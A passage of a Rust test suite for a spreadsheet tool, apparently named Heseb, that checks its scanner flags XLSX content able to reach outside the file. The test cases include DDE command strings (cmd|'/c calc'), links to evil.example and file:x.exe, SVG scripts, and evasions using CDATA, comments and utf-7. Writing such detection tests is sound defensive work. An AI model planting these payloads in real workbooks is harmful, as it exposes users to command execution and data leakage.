            "HYPERLINK(A2)&amp;WEBSERVICE(A2)",
            Some("HYPERLINK and WEBSERVICE in"),
        ),
        (
            "HYPERLINK(\"https://a/\",\"x\")&amp;[1]S!A1",
            Some("references to other workbooks in"),
        ),
        (
            long.as_str(),
            Some("HYPERLINK, in a formula Heseb cannot read, in"),
        ),
        ("RUN(1)&amp;HYPERLINK(\"https://a/\",\"x\")", None),
        ("RUN(1)", None),
        ("Image+1", None),
        ("_xlfn.LET(_xlpm.webservice,1,_xlpm.webservice+1)", None),
    ] {
        let all = said_of(&book(formula), CHANGE);
        match want {
            Some(want) => {
                assert_eq!(all.len(), 1, "{formula}: {all:?}");
                let want = format!("holds {want} Invoice!A1");
                assert!(all[0].message.contains(&want), "{formula}: {all:?}");
            }
            None => assert!(all.is_empty(), "{formula}: {all:?}"),
        }
    }
    // Where nothing may reach out, what nobody can tell is refused as well.
    for formula in ["MyOwn(A2)", "1+++*"] {
        assert!(said_of(&book(formula), CHANGE).is_empty(), "{formula}");
        assert!(
            edit(&book(formula), CHANGE, &is_closed()).is_err(),
            "{formula}"
        );
    }
    // A copy of the sheet is refused for the same.
    let copy = r#"{ "heseb": 1, "sheets": [{ "copy": "Invoice", "as": "Two" }] }"#;
    for (formula, out) in [
        ("WEBSERVICE (A2)", true),
        ("EXEC (A2)", true),
        ("IF(1,_xlfn.WEBSERVICE)(A2)", true),
        ("RUN(1)", false),
        ("Image+1", false),
        ("Uses", false),
    ] {
        let done = edit(&book(formula), copy, &is_closed());
        assert_eq!(adds_a_way(&done), out, "{formula}");
        assert_eq!(done.is_err(), out, "{formula}");
    }
    // Damage elsewhere does not hide what was found.
    let mut parts: Vec<(String, Vec<u8>)> =
        unzip(&book("_xlfn.WEBSERVICE(A2)")).into_iter().collect();
    parts.push(("xl/zz/_rels/x.xml.rels".into(), "<Relationships><a".into()));
    let all = said_of(&zip_of(&parts), CHANGE);
    assert!(
        all.iter()
            .any(|p| p.message.contains("WEBSERVICE in Invoice!A1"))
    );
    assert!(all.iter().any(|p| p.message.contains("cannot read")));
}

/// What a second review got past the check, and what it found refused though it
/// does no harm.
#[test]
fn hidden_ways_out_are_found_and_ordinary_workbooks_pass() {
    let cell =
        |f: &str| format!("<sheetData><row r=\"1\"><c r=\"A1\"><f>{f}</f></c></row></sheetData>");
    let name = |n: &str, f: &str| format!("<definedName name=\"{n}\">{f}</definedName>");
    let newer = |f: &str| {
        format!(
            "<sheetData/><extLst><ext><x14:dataValidations><x14:dataValidation type=\"custom\"><x14:formula1><xm:f>{f}</xm:f></x14:formula1><xm:sqref>A1</xm:sqref></x14:dataValidation></x14:dataValidations></ext></extLst>"
        )
    };
    let link =
        |a: &str| format!("<sheetData/><hyperlinks><hyperlink ref=\"A1\" {a}/></hyperlinks>");
    let lambda = "_xlfn.LAMBDA(_xlpm.x,_xlpm.x)";
    for (names, sheet, bad) in [
        (
            String::new(),
            newer("_xlfn.WEBSERVICE(\"https://a/\"&amp;A1)"),
            true,
        ),
        (String::new(), newer("cmd|'/c calc'!A0"), true),
        (String::new(), newer("Data!$A$1:$A$3"), false),
        (
            name("REGISTER.ID", "1"),
            cell("REGISTER.ID(\"a\",\"b\")"),
            true,
        ),
        (name("CALL", lambda), cell("CALL(\"a\",\"b\")"), true),
        (name("EXEC", "1"), cell("EXEC(\"a\")"), true),
        (name("EXEC", lambda), cell("EXEC(\"a\")"), false),
        (
            String::new(),
            link("r:id=\"\" location=\"[\\\\a\\x.xlsx]S!A1\""),
            true,
        ),
        (
            String::new(),
            link("z:id=\"1\" location=\"[\\\\a\\x.xlsx]S!A1\""),
            true,
        ),
        // No such relationship leads to a page.
        (String::new(), link("r:id=\"r1\" location=\"/a/b\""), true),
        (String::new(), link("location=\"file:x.exe\""), true),
        (String::new(), link("location=\"cmd|'x'!A1\""), true),
        (
            String::new(),
            link("location=\"_x005C__x005C_evil_x005C_x\""),
            true,
        ),
        (String::new(), link("location=\"$A$1:$B$2,C:D,1:2\""), false),
        (String::new(), link("location=\"'A|B'!A1\""), false),
        (
            String::new(),
            link("location=\"Table1[[Net]:[Tax]]\""),
            false,
        ),
        (String::new(), link("location=\"Total\""), false),
        (
            String::new(),
            cell("_x0057_EBSERVICE(\"https://a/\")"),
            true,
        ),
        (String::new(), cell("_xlfn._xlfn.WEBSERVICE(A2)"), true),
        (String::new(), cell("_xlws._xlfn.WEBSERVICE(A2)"), true),
        (
            name("_xlnm.Print_Titles", "Data!$A:$B,Data!$1:$2"),
            cell("1+1"),
            false,
        ),
        (
            name("_xlnm.Print_Area", "Data!$A$1:$B$2,Data!$D$1:$E$2"),
            cell("1+1"),
            false,
        ),
        (name("Gone", "#REF!$A$1:$B$3"), cell("#REF!A1+1"), false),
        (String::new(), cell("#REF!WEBSERVICE(A2)"), true),
        (name("Total", "Data!$A$1"), cell("[0]!Total+1"), false),
        (
            String::new(),
            cell(
                &format!("LEN(\"{}\")", "ä".repeat(200))
                    .replace("LEN", &format!("{}LEN", "0+".repeat(3900))),
            ),
            false,
        ),
        (
            String::new(),
            cell(&vec!["_xlfn.STDEV.S(1,2)"; 420].join("+")),
            false,
        ),
        (
            String::new(),
            cell("IFERROR(__xludf.DUMMYFUNCTION(\"\"\"x\"\"\"),1)"),
            false,
        ),
    ] {
        let file = template(&names, &sheet);
        let open = said_of(&file, CHANGE);
        assert_eq!(!open.is_empty(), bad, "{names} {sheet}: {open:?}");
        let refused = edit(&file, CHANGE, &is_closed());
        let short: String = sheet.chars().take(300).collect();
        assert_eq!(
            refused.is_err(),
            bad,
            "{names} {short}: {:?}",
            refused.err()
        );
    }
    // An unknown function in a scale of colours.
    let scale = "<sheetData/><conditionalFormatting sqref=\"A1\"><cfRule type=\"colorScale\" priority=\"1\"><colorScale><cfvo type=\"formula\" val=\"MyAddin(A1)\"/></colorScale></cfRule></conditionalFormatting>";
    assert!(edit(&template("", scale), CHANGE, &is_closed()).is_err());

    let mash = "<DataMashup xmlns=\"http://schemas.microsoft.com/DataMashup\">x</DataMashup>";
    let chart = "application/vnd.openxmlformats-officedocument.drawingml.chart+xml";
    let wide = format!("<?xml version=\"1.0\" encoding=\"utf-7\"?>{mash}")
        .replace("DataMashup", "Data+AE0-ashup");
    for (part, kind, text, bad) in [
        (
            "customXml/item1.dat",
            "application/octet-stream",
            mash,
            true,
        ),
        ("customXml/item1.xml", "", wide.as_str(), true),
        (
            "xl/drawings/d.xml",
            "",
            "<a><z:sheetData xmlns:z=\"z\"><d:sp macro=\"[0]!Go\"/></z:sheetData></a>",
            true,
        ),
        (
            "xl/drawings/d.xml",
            "",
            "<a><z:f><d:sp macro=\"[0]!Go\"/></z:f></a>",
            true,
        ),
        (
            "xl/drawings/v.vml",
            "",
            "<xml><y:FmlaMacro>[0]!Go</y:FmlaMacro></xml>",
            true,
        ),
        (
            "xl/drawings/v.vml",
            "",
            "<xml><v:shape href=\"#S!A1:B2\"/></xml>",
            false,
        ),
        (
            "xl/charts/chart1.xml",
            chart,
            "<c:chart><c:f>[0]!Sales</c:f></c:chart>",
            false,
        ),
        (
            "xl/media/i.svg",
            "image/svg+xml",
            "<!DOCTYPE svg><svg xmlns=\"http://www.w3.org/2000/svg\"/>",
            false,
        ),
        (
            "xl/media/i.svg",
            "image/svg+xml",
            "<svg><image xlink:href=\"http://evil.example/i.png\"/></svg>",
            true,
        ),
        ("xl/media/i.bin", "", "<not xml", false),
    ] {
        let all = said_of(&with_parts("<sheetData/>", &[(part, kind, text)]), CHANGE);
        assert_eq!(!all.is_empty(), bad, "{part} {text}: {all:?}");
    }
    // Objects of the workbook part, and texts that are none.
    let mut parts: Vec<(String, Vec<u8>)> =
        unzip(&template("", "<sheetData/>")).into_iter().collect();
    for (part, data) in &mut parts {
        let text = String::from_utf8_lossy(data).into_owned();
        if part == "xl/workbook.xml" {
            *data = text.replace("</workbook>", "<webPublishObjects><webPublishObject id=\"1\" destinationFile=\"x\"/></webPublishObjects></workbook>").into();
        }
        if part == "xl/_rels/workbook.xml.rels" {
            *data = text.replacen("<Relationship ", "<Relationship Id=\"rX\" Type=\"urn:x/sharedStrings\" Target=\"/customXml/item1.xml\"/><Relationship ", 1).into();
        }
    }
    parts.push(("customXml/item1.xml".into(), mash.into()));
    let all = said_of(&zip_of(&parts), CHANGE);
    assert!(
        all.iter().any(|p| p.message.contains("web page")),
        "{all:?}"
    );
    assert!(
        all.iter().any(|p| p.message.contains("Power Query")),
        "{all:?}"
    );
    // Many tags that never end are gone over once.
    let long = format!("<xml>{}/></xml>", "<x:fmla".repeat(1_000_000));
    let start = Instant::now();
    said_of(
        &with_parts("<sheetData/>", &[("xl/drawings/v.vml", "", &long)]),
        CHANGE,
    );
    assert!(
        start.elapsed() < Duration::from_secs(20),
        "{:?}",
        start.elapsed()
    );
}

/// Workbooks Heseb writes itself can be changed where nothing may reach out,
/// unless they were asked to hold something that does.
#[test]
fn harmless_workbooks_are_not_refused() {
    let dir = format!("{}/../../examples", env!("CARGO_MANIFEST_DIR"));
    let mut seen = 0;
    let files = std::fs::read_dir(dir).expect("examples").flatten();
    let mut all: Vec<(String, String)> = files
        .filter(|f| f.path().extension().is_some_and(|e| e == "json"))
        .map(|f| {
            let text = std::fs::read_to_string(f.path()).expect("text");
            (f.path().display().to_string(), text)
        })
        .collect();
    for (part, _) in heseb::parts::parts() {
        all.push((
            part.into(),
            heseb::parts::example(part).expect("one").into(),
        ));
    }
    for (name, json) in all {
        // Some are changes, or want data or pictures.
        let Ok(book) = heseb::render(&json, &is_closed()) else {
            continue;
        };
        let done = edit(&book.xlsx, r#"{ "heseb": 1 }"#, &is_closed());
        assert!(done.is_ok(), "{name}: {:?}", done.err());
        seen += 1;
    }
    assert!(seen > 10, "{seen}");
}

/// A text in several pieces is one text for Excel, and so it is for Heseb,
/// wherever it is read.
#[test]
fn formulas_in_pieces_are_read_whole() {
    for formula in [
        "<![CDATA[WEBSERVICE(\"https://e/\"&A2)]]>",
        "WEB<!-- x -->SERVICE(\"https://e/\")",
        "WEB<?x y?>SERVICE(\"https://e/\")",
        "WEB<x>SERV</x>ICE(\"https://e/\")",
        "&#87;EB<![CDATA[SERV]]><!---->ICE(\"https://e/\")",
    ] {
        let cell = format!(
            "<sheetData><row r=\"1\"><c r=\"A1\"><f>{formula}</f><v>1</v></c></row></sheetData>"
        );
        let file = template("", &cell);
        let all = said_of(&file, CHANGE);
        assert_eq!(all.len(), 1, "{formula}: {all:?}");
        assert!(all[0].message.contains("WEBSERVICE in Invoice!A1"));
        let seen = inspect(&file, &Limits::default()).expect("read");
        assert_eq!(seen["outside"]["WEBSERVICE"], 1, "{formula}: {seen}");
        let name = format!("<definedName name=\"N\">{formula}</definedName>");
        let file = template(&name, "<sheetData/>");
        assert_eq!(said_of(&file, CHANGE).len(), 1, "{formula}");
        let seen = inspect(&file, &Limits::default()).expect("read");
        assert_eq!(seen["outside"]["WEBSERVICE"], 1, "{formula}: {seen}");
    }
    // A harmless one is calculated, and its values are read.
    let plain = r#"{ "heseb": 1, "sheets": [{ "name": "S", "rows": [[4, { "formula": "=A1*C1&\"<\"" }, 1]] }] }"#;
    let made = heseb::render(plain, &Limits::default()).expect("a workbook");
    let mut parts: Vec<(String, Vec<u8>)> = unzip(&made.xlsx).into_iter().collect();
    for (name, data) in &mut parts {
        if name == "xl/worksheets/sheet1.xml" {
            let old = String::from_utf8(data.clone()).expect("text");
            let new = old.replace("<v>4</v>", "<v><![CDATA[4]]></v>").replace(
                "A1*C1&amp;\"&lt;\"</f>",
                "A<!-- x -->1*C1<![CDATA[&\"<\"]]></f>",
            );
            assert_eq!(new.matches("CDATA").count(), 2, "{new}");
            *data = new.into();
        }
    }
    let change = r#"{ "heseb": 1, "cells": { "S": { "C1": 2 } } }"#;
    let done = edit(&zip_of(&parts), change, &is_closed()).expect("changed");
    let sheet = unzip(&done.xlsx)
        .into_iter()
        .find(|(n, _)| n == "xl/worksheets/sheet1.xml")
        .map(|(_, d)| String::from_utf8(d).expect("text"))
        .expect("the sheet");
    assert!(
        sheet.contains("A1*C1&amp;\"&lt;\"</f><v>8&lt;</v>"),
        "{sheet}"
    );
}

/// A relationship counts by what it is and where it leads, not by how that is
/// written or what the part is called.
#[test]
fn relationships_out_of_the_file_are_found() {
    let ocx = "<ax:ocx xmlns:ax=\"a\"><ax:ocxPr ax:name=\"Location\" ax:value=\"https://evil.example/\"/></ax:ocx>";
    let rel = |kind: &str, target: &str, mode: &str| {
        relation(kind, target, true).replace("\"External\"", &format!("\"{mode}\""))
    };
    let sheet = "xl/worksheets/_rels/sheet2.xml.rels";
    for (kind, target, mode, out) in [
        ("oleObject", "https://evil.example/x.rtf", "External", true),
        (
            "package",
            "file://///evil.example/s/x.docx",
            "External",
            true,
        ),
        ("control", "https://evil.example/a.xml", "External", true),
        ("image", "https://evil.example/a.png", "external", true),
        ("image", "https://evil.example/a.png", " EXTERNAL ", true),
        ("image", "https://evil.example/a.png", "Internal", true),
        ("image", "//evil.example/a.png", "Internal", true),
        ("image", "\\\\evil.example\\a.png", "Internal", true),
        ("hyperlink", "file:///c:/x.exe", "external", true),
        ("hyperlink", "file:///c:/x.exe", "Internal", true),
        ("hyperlink", "javascript:x", "External", true),
        ("somethingNew", "https://evil.example/", "External", true),
        ("hyperlink", "https://a.example/", "External", false),
        ("hyperlink", "mailto:a@a.example", "External", false),
        ("hyperlink", "#Data!A1", "External", false),
    ] {
        let rels = rel(kind, target, mode);
        let file = with_parts("<sheetData/>", &[(sheet, "", &rels)]);
        let all = said_of(&file, CHANGE);
        assert_eq!(
            all.len(),
            usize::from(out),
            "{kind} {target} {mode}: {all:?}"
        );
        let seen = inspect(&file, &Limits::default()).expect("read");
        let none = seen["outside"].as_object().is_some_and(|o| o.is_empty());
        assert_eq!(none, !out, "{kind} {target} {mode}: {seen}");
    }
    let page = rel("hyperlink", "https://evil.example/a.png", "External");
    let cases: [(&[(&str, &str, &str)], &str); 4] = [
        (&[("xl/o/a.xml", "", ocx)], "controls in"),
        // A link to a page that is not clicked but loaded.
        (
            &[
                (
                    "xl/richData/a.xml",
                    "",
                    "<w:s xmlns:w=\"w\" xmlns:r=\"r\"><w:address r:id=\"r1\"/></w:s>",
                ),
                ("xl/richData/_rels/a.xml.rels", "", &page),
            ],
            "pictures from the web in the part xl/richData/a.xml",
        ),
        (
            &[
                (
                    "xl/drawings/d.xml",
                    "",
                    "<a:blip xmlns:a=\"a\" xmlns:r=\"r\" r:link=\"r1\"/>",
                ),
                ("xl/drawings/_rels/d.xml.rels", "", &page),
            ],
            "other parts from outside in the part xl/drawings/d.xml",
        ),
        (
            &[("xl/drawings/_rels/v.vml.rels", "", &page)],
            "other parts from outside in the part xl/drawings/v.vml",
        ),
    ];
    for (parts, want) in cases {
        let all = said_of(&with_parts("<sheetData/>", parts), CHANGE);
        assert_eq!(all.len(), 1, "{want}: {all:?}");
        assert!(all[0].message.contains(want), "{want}: {all:?}");
    }
    let clicked = "<a:hlinkClick xmlns:a=\"a\" xmlns:r=\"r\" r:id=\"r1\"/>";
    let parts = [
        ("xl/drawings/d.xml", "", clicked),
        ("xl/drawings/_rels/d.xml.rels", "", page.as_str()),
    ];
    assert!(said_of(&with_parts("<sheetData/>", &parts), CHANGE).is_empty());
    // Objects that load by themselves, and links and formulas to other files.
    for (more, want) in [
        (
            "<oleObjects><oleObject progId=\"x\" autoLoad=\"1\" shapeId=\"1\"/></oleObjects>",
            Some("loaded by themselves"),
        ),
        (
            "<oleObjects><oleObject progId=\"x\" link=\"[1]!a\" shapeId=\"1\"/></oleObjects>",
            Some("links to other workbooks or programs"),
        ),
        (
            "<hyperlinks><hyperlink ref=\"B7\" location=\"'[\\\\evil\\s\\x.xlsx]S'!A1\"/></hyperlinks>",
            Some("links to files or programs in Invoice!B7, to \"'[\\\\evil"),
        ),
        (
            "<hyperlinks><hyperlink ref=\"B7\" location=\"Data!A1\"/></hyperlinks>",
            None,
        ),
    ] {
        let all = said_of(&template("", &format!("<sheetData/>{more}")), CHANGE);
        assert_eq!(all.len(), usize::from(want.is_some()), "{more}: {all:?}");
        if let Some(want) = want {
            assert!(all[0].message.contains(want), "{want}: {all:?}");
        }
    }
    let cell = "<sheetData><row r=\"1\"><c r=\"A1\"><f>HYPERLINK(\"#\"&amp;A2,\"x\")</f></c></row></sheetData>";
    let all = said_of(&template("", cell), CHANGE);
    assert!(all.len() == 1 && all[0].message.contains("HYPERLINK in Invoice!A1"));
}

/// Every part is read for what it is, whatever its name and its spelling.
#[test]
fn names_encodings_and_spellings_hide_nothing() {
    // A sheet that is called like an old drawing or a picture.
    let cell = "<sheetData><row r=\"1\"><c r=\"A1\"><f>_xlfn.WEBSERVICE(\"https://e/\")</f></c></row></sheetData>";
    for ending in ["vml", "svg", "dat"] {
        let old: Vec<(String, Vec<u8>)> = unzip(&template("", cell)).into_iter().collect();
        let sheet = old
            .iter()
            .find(|(n, d)| {
                n.contains("/sheet") && String::from_utf8_lossy(d).contains("WEBSERVICE")
            })
            .map(|(n, _)| n.clone())
            .expect("the sheet");
        let new = sheet.replace(".xml", &format!(".{ending}"));
        let (short, short_new) = (&sheet[3..], &new[3..]);
        let parts: Vec<(String, Vec<u8>)> = (old.iter())
            .map(|(n, d)| match n.as_str() {
                "[Content_Types].xml" | "xl/_rels/workbook.xml.rels" => {
                    let text = String::from_utf8(d.clone()).expect("text");
                    (n.clone(), text.replace(short, short_new).into_bytes())
                }
                _ => (n.replace(&sheet, &new), d.clone()),
            })
            .collect();
        let all = said_of(&zip_of(&parts), CHANGE);
        assert_eq!(all.len(), 1, "{ending}: {all:?}");
        assert!(
            all[0].message.contains("WEBSERVICE in Invoice!A1"),
            "{all:?}"
        );
    }
    let far = format!(
        "<?xml version=\"1.0\"{}encoding=\"utf-7\"?><a/>",
        " ".repeat(300)
    );
    let endless = format!("<?xml version=\"1.0\"{}?><a/>", " ".repeat(9000));
    let drawing = |inner: &str| format!("<xml xmlns:x=\"x\"><br>{inner}</xml>");
    let vml: Vec<(String, bool)> = vec![
        (drawing("<x:FmlaMacro><!-- -->[0]!m</x:FmlaMacro>"), true),
        (
            drawing("<x:FmlaMacro><![CDATA[[0]!m]]></x:FmlaMacro>"),
            true,
        ),
        (drawing("<x:FmlaMacro><b>[0]!m</b></x:FmlaMacro>"), true),
        (drawing("<x:FmlaMacro a=\"/>\">[0]!m</x:FmlaMacro>"), true),
        (
            drawing("<x:FmlaPict>WEB<!-- -->SERVICE(\"https://e/\")</x:FmlaPict>"),
            true,
        ),
        (drawing("<v:imagedata z:href=\"https://e/x.png\"/>"), true),
        (drawing("<v:imagedata href=\"https://e/x.png\"/>"), true),
        (drawing("<v:imagedata src=https://e/x.png />"), true),
        (
            drawing(
                "<v:shape href=\"https://e/\"/><x:FmlaMacro></x:FmlaMacro><x:FmlaMacro/><!-- a -->",
            ),
            false,
        ),
        (
            drawing("<x:FmlaLink>Data!$A$1</x:FmlaLink><!-- open"),
            false,
        ),
    ];
    for (text, out) in &vml {
        let all = said_of(
            &with_parts("<sheetData/>", &[("xl/drawings/v.vml", "", text)]),
            CHANGE,
        );
        assert_eq!(all.len(), usize::from(*out), "{text}: {all:?}");
    }
    for (name, text, out) in [
        ("customXml/item1.xml", far.as_str(), true),
        ("customXml/item1.xml", endless.as_str(), true),
        (
            "xl/media/a.svg",
            "<!DOCTYPE svg [<!ENTITY u \"https://e/x.png\">]><svg><image href=\"&u;\"/></svg>",
            true,
        ),
        (
            "xl/media/a.svg",
            "<svg><style>@import url(https://e/a.css);</style></svg>",
            true,
        ),
        (
            "xl/media/a.svg",
            "<svg><a style=\"fill:url(&quot;https://e/a&quot;)\"/></svg>",
            true,
        ),
        (
            "xl/media/a.svg",
            "<svg><a style=\"fill:url(#g)\"/><b fill=\"url('#g')\"/><image href=\"data:image/png;base64,AA\"/></svg>",
            false,
        ),
        (
            "xl/threadedComments/t1.xml",
            "<a><hyperlink startIndex=\"0\" url=\"file:///c:/x.exe\"/></a>",
            true,
        ),
        (
            "xl/threadedComments/t1.xml",
            "<a><hyperlink startIndex=\"0\" url=\"https://a.example/\"/></a>",
            false,
        ),
    ] {
        let all = said_of(&with_parts("<sheetData/>", &[(name, "", text)]), CHANGE);
        assert_eq!(!all.is_empty(), out, "{text}: {all:?}");
    }
    // Beside a link to a page the place is one on that page.
    let page = "<Relationship Id=\"page\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink\" Target=\"https://example.org/a\" TargetMode=\"External\"/></Relationships>";
    for to in ["/x?filter[a]=1", "file=https://example.org/a.pdf", "/a/b"] {
        let link = format!(
            "<sheetData/><hyperlinks><hyperlink ref=\"A1\" r:id=\"page\" location=\"{to}\"/></hyperlinks>"
        );
        let mut parts: Vec<(String, Vec<u8>)> = unzip(&template("", &link)).into_iter().collect();
        let sheet = (parts.iter())
            .find(|(_, d)| String::from_utf8_lossy(d).contains("location="))
            .map(|(n, _)| n.replace("worksheets/", "worksheets/_rels/") + ".rels")
            .expect("the sheet");
        match parts.iter_mut().find(|(n, _)| *n == sheet) {
            Some((_, d)) => {
                let old = String::from_utf8(d.clone()).expect("text");
                *d = old.replace("</Relationships>", page).into();
            }
            None => {
                let text = format!(
                    "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">{page}"
                );
                parts.push((sheet, text.into()));
            }
        }
        let all = said_of(&zip_of(&parts), CHANGE);
        assert!(all.is_empty(), "{to}: {all:?}");
    }
}

/// What is joined where a comment was taken out is sound XML, and what CDATA
/// grows to counts.
#[test]
fn texts_put_together_stay_sound_and_bounded() {
    let cell = "<sheetData><row r=\"1\"><c r=\"A1\" t=\"inlineStr\"><is><t>b]]<!-- c -->&gt;z</t></is></c><c r=\"B1\" t=\"inlineStr\"><is><t>b]<?a b?>]>z<![CDATA[]]]]>></t></is></c></row></sheetData>"
        .replace("-->&gt;z", "-->>z");
    let done = edit(&template("", &cell), CHANGE, &is_closed()).expect("changed");
    let sheet = unzip(&done.xlsx)
        .into_values()
        .map(|d| String::from_utf8_lossy(&d).into_owned())
        .find(|d| d.contains("inlineStr") && d.contains("H1"))
        .expect("the sheet");
    assert!(!sheet.contains("]]>"), "{sheet}");
    assert_eq!(sheet.matches("b]]&gt;z").count(), 2, "{sheet}");
    assert!(sheet.contains("z]]&gt;</t>"), "{sheet}");
    let many = format!("<sheetData/><x><![CDATA[{}]]></x>", "&".repeat(3_000_000));
    let file = template("", &many);
    let small = Limits {
        unpacked_bytes: 4_000_000,
        ..Limits::default()
    };
    assert!(edit(&file, CHANGE, &Limits::default()).is_ok());
    assert!(edit(&file, CHANGE, &small).is_err());
}

/// What a third review got past the check, and what it found refused though it
/// does no harm.
#[test]
fn what_looks_harmless_at_first_is_found() {
    let cell =
        |f: &str| format!("<sheetData><row r=\"1\"><c r=\"A1\"><f>{f}</f></c></row></sheetData>");
    let name = |n: &str, f: &str| format!("<definedName name=\"{n}\">{f}</definedName>");
    let link =
        |a: &str| format!("<sheetData/><hyperlinks><hyperlink ref=\"A1\" {a}/></hyperlinks>");
    let function = "_xlfn.LAMBDA(_xlpm.x,_xlpm.x+1)";
    let dummy = |f: &str| cell(&format!("IFERROR(__xludf.DUMMYFUNCTION({f}),1)"));
    let none = String::new;
    let mut wrong: Vec<String> = Vec::new();
    for (names, sheet, bad) in [
        // A call of a name is one only where the name holds a function.
        (
            name("NEWFETCH", "1"),
            cell("NEWFETCH(\"https://e/\")"),
            true,
        ),
        (name("NEWFETCH", "Data!$A$1"), cell("NEWFETCH(A2)"), true),
        (name("Twice", function), cell("Twice(2)"), false),
        (
            name("Twice", function) + &name("Also", "Twice"),
            cell("Also(2)"),
            false,
        ),
        (
            name("Twice", &format!("_xlfn.LET(_xlpm.a,1,{function})")),
            cell("Twice(2)"),
            false,
        ),
        (
            name("Uses", "NEWFETCH(1)") + &name("NEWFETCH", "1"),
            cell("1"),
            true,
        ),
        (
            none(),
            cell("_xlfn.LET(_xlpm.NEWFETCH,1,_xlpm.NEWFETCH(2))"),
            true,
        ),
        (none(), cell("_xlfn.MAP(A2:A3,_xleta.NEWFETCH)"), true),
        (none(), cell("_xlfn.MAP(A2:A3,_xlfn.NEWFETCH)"), true),
        (none(), cell("_xlfn.MAP(A2:A3,_xleta.ABS)"), false),
        // Functions that LET and LAMBDA give a name to.
        (
            none(),
            cell(&format!("_xlfn.LET(_xlpm.Q,{function},_xlpm.Q(5))")),
            false,
        ),
        (none(), cell("_xlfn.LET(Q,_xlfn.LAMBDA(x,x+1),Q(5))"), false),
        (
            name("F", &format!("_xlfn.LET(_xlpm.Q,{function},_xlpm.Q(5))")),
            cell("F+1"),
            false,
        ),
        (
            none(),
            cell("_xlfn.LAMBDA(_xlpm.f,_xlpm.f(5))(_xlfn.LAMBDA(_xlpm.x,_xlpm.x))"),
            false,
        ),
        (
            none(),
            cell("_xlfn.LET(WEBSERVICE,_xlfn.LAMBDA(x,x+1),WEBSERVICE(5))"),
            true,
        ),
        // Other workbooks without square brackets.
        (none(), cell("'\\\\e\\s\\x.xlsx'!Nm"), true),
        (none(), cell("'x.xlsx'!Nm"), true),
        (none(), cell("x.xlsx!Nm+1"), true),
        (none(), cell("'C:\\a\\it''s.xlsx'!Nm"), true),
        (none(), cell("SUM('/a/x.xlsx'!Nm)"), true),
        (name("N", "'x.xlsx'!Nm"), cell("1"), true),
        (
            none(),
            cell("SUM('Data'!A1,Data!A2,data!A3)&amp;\"'x.xlsx'!Nm\""),
            false,
        ),
        (none(), cell("SUM('Data:Invoice'!A1)+#REF!+#DIV/0!"), false),
        // What is left of a formula of Google Sheets runs there again.
        (none(), dummy("\"IMPORTDATA(\"\"https://e/\"\")\""), true),
        (
            none(),
            dummy("\"QUERY(IMPORTRANGE(\"\"a\"\",\"\"b\"\"))\""),
            true,
        ),
        (
            none(),
            dummy("\"IMPORT\"&amp;\"DATA(\"\"https://e/\"\")\""),
            true,
        ),
        (none(), dummy("A2"), true),
        (none(), dummy("\"UNIQUE(A2:A9)\""), false),
        (none(), dummy("\"\"\"COMPUTED_VALUE\"\"\""), false),
        // Links of cells.
        (none(), link("r:id=\"rId77\""), true),
        (none(), link("location=\"T[Umsatz/Jahr]\""), false),
        (
            none(),
            link("location=\"T[[#All],[a'[b!c]:[d\\e|f]]\""),
            false,
        ),
        (none(), link("location=\"T[a]\\\\e\\x[b]\""), true),
        (none(), link("location=\"'x.xlsx'!Nm\""), true),
        (none(), link("location=\"Gone!A1\""), false),
        // Tags in a formula.
        (none(), cell("1+<x/>1"), true),
        (none(), cell("1<x>+1</x>"), true),
        (name("N", "1+<x/>1"), cell("1"), true),
    ] {
        let file = template(&names, &sheet);
        let refused = edit(&file, CHANGE, &is_closed());
        if refused.is_err() != bad {
            wrong.push(format!("{names} {sheet}: {:?}", refused.err()));
        }
    }
    let twice = |attr: &str| format!("<definedName name=\"N\" {attr}>Data!$A$1</definedName>");
    for (attr, bad) in [
        ("xlm=\"1\"", true),
        ("vbProcedure=\"true\"", true),
        ("function=\" 1 \"", true),
        ("xlm=\"0\" hidden=\"1\"", false),
    ] {
        let all = said_of(&template(&twice(attr), "<sheetData/>"), CHANGE);
        if all.len() != usize::from(bad) {
            wrong.push(format!("{attr}: {all:?}"));
        }
    }
    let svg = "image/svg+xml";
    let web = "<x:webImagesSrd xmlns:x=\"x\" xmlns:r=\"r\"><x:webImageSrd><x:address r:id=\"r1\"/></x:webImageSrd></x:webImagesSrd>";
    let inside = |target: &str| relation("hyperlink", target, false);
    let to_file = inside("#'[\\\\evil\\x.xlsx]S'!A1");
    let coded = inside("#'%5B%5C%5Cevil%5Cx.xlsx%5DS'!A1");
    let bare = inside("#'x.xlsx'!Nm");
    let place = inside("#'50%'!A1");
    let sheet = "xl/worksheets/_rels/sheet2.xml.rels";
    let odd = relation("somethingNew", "../new/a.dat", false);
    let known = relation("printerSettings", "../printerSettings/a.bin", false);
    for (part, kind, text, bad) in [
        ("xl/media/i.svg", svg, "<svg><script>x</script></svg>", true),
        (
            "xl/media/i.svg",
            svg,
            "<svg><s:script xmlns:s=\"s\" /></svg>",
            true,
        ),
        ("xl/media/i.svg", svg, "<svg onload=\"x\"/>", true),
        (
            "xl/media/i.svg",
            svg,
            "<svg><g a='1'\nONCLICK = x/></svg>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<svg><a href=\"https://e/\"/></svg>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<svg><set attributeName=\"xlink:href\" to=\"https://e/\"/></svg>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<?xml-stylesheet href=\"https://e/\"?><svg/>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<svg><g style=\"fill:u&#114;l(https://e/)\"/></svg>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<svg><style>a{fill:\\75 rl(https://e/)}</style></svg>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<svg><style>a{b:image-set(\"https://e/\" 1x)}</style></svg>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<svg><image href=\"data:image/svg+xml,&lt;svg/>\"/></svg>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<!DOCTYPE svg SYSTEM \"https://e/a.dtd\"><svg/>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
            "<svg><foreignObject><iframe/></foreignObject></svg>",
            true,
        ),
        (
            "xl/media/i.png",
            "image/png",
            "<svg><image href=\"https://e/\"/></svg>",
            true,
        ),
        (
            "xl/media/i.svg",
            svg,
